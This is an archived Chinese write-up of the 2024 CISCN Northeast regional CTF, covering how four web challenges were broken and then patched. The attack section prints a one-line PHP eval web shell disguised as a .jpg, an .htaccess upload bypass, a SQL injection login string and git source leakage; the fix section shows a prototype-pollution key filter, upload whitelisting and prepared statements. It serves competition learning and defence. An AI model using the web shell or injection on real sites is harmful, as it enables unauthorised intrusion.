---
title: 2024 CISCN 东北分区赛 Writeup
author: nvme0n1p
blog_name: 溴化锂的笔记本
blog_url: https://nvme0n1p.dev/
source_url: https://nvme0n1p.dev/posts/2024-ciscn-semi-wp
published_at: '2024-06-02'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- CTF
- 技术
- 题解
summary: 在学校打比赛早上都不起床了，
license: 版权归原作者所有
content_hash: sha256:88a6c619c7c58a09230a500712e0084de422b0be18e2e7dbb848cd01125b8035
---

> **原文标题**：2024 CISCN 东北分区赛 Writeup
> **作者 / 博客**：nvme0n1p（[溴化锂的笔记本](https://nvme0n1p.dev/)）
> **原文链接**：<https://nvme0n1p.dev/posts/2024-ciscn-semi-wp>
> **发布日期**：2024-06-02 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

### BREAK

#### simple_upload

抓个包改包

上传失败。

![](./images/01.webp)

apache服务想到.htaccess修改头。然后jpg里放马。

![](./images/02.webp)

上传马`1.jpg`

```php
<?php
eval($_POST("cmd"))?>
```

蚁剑连接，使用插件绕过disable_function，调用/readflag，得到flag。

![](./images/03.webp)

#### baselogic

看请求头发现给了一个cookie。

![](./images/04.webp)

访问dwdwgadag.html，可以登录到aaa账户。

猜测有sql注入，尝试万能密码`1' or 1='1`

得到flag。

![](./images/05.webp)

#### welcome

F12。

![](./images/06.webp)

#### leakleak

访问发现源代码F12看到提示.git。

git源码泄露，通过githack还原。历史版本，

![](./images/07.webp)

得到find_me.php。无字符eval。

### FIX

#### CyberHunter

过滤 `__proto__`、`constructor`、"prototype" 等关键词，防止原型链污染

```javascript
function cleanObject(obj) {
    for (const prop in obj) {
        if (prop === '__proto__' || prop === 'constructor' || prop === 'prototype') {
            delete obj[prop];
        } else if (typeof obj[prop] === 'object') {
            cleanObject(obj[prop]);
        }
    }
}

function parseObject(str) {
    let obj = JSON.parse(str);
    cleanObject(obj);
    return obj;
}

cleanObject(req.body)
const { username, password } = req.body

let user = {
    username: parseObject(username),
    password: parseObject(password),
    auth: "GenshinImpact"
}
```

#### simple_upload

修改黑名单为白名单

```php
if(!preg_match("/jpg|jpeg|png|gif/"))
```

#### leakleak

删除 backdoor 和 .git 泄露

#### baselogic

修复 sql 注入漏洞

```php
$checkEmailSql = $conn->prepare("SELECT * FROM users WHERE username=?");
$checkEmailSql->bind_param("s", $username);
$checkEmailSql->execute();
$checkResult = $checkEmailSql->get_result();

$insertTokenSql = $conn->prepare("REPLACE INTO password_reset_tokens (username, token) VALUES (?, ?)");
$insertTokenSql->bind_param("ss", $username, $token);
$insertTokenSql->execute();

$sql = $conn->prepare("SELECT * FROM users WHERE username=? AND password=?");
$sql->bind_param("ss", $username, $password);
$sql->execute();
$result = $sql->get_result();

$checkTokenSql = $conn->prepare("SELECT * FROM password_reset_tokens WHERE token=? AND username=?");
$checkTokenSql->bind_param("ss", $token, $user);
$checkTokenSql->execute();
$checkResult = $checkTokenSql->get_result();

$updatePasswordSql = $conn->prepare("UPDATE users SET password=? WHERE username=?");
$updatePasswordSql->bind_param("ss", $newPassword, $user);
$updatePasswordSql->execute();

$deleteTokenSql = $conn->prepare("DELETE FROM password_reset_tokens WHERE token=?");
$deleteTokenSql->bind_param("s", $token);
$deleteTokenSql->execute();
```

修复逻辑漏洞

```php
$token = base64_encode(bin2hex(random_bytes(5)));
```
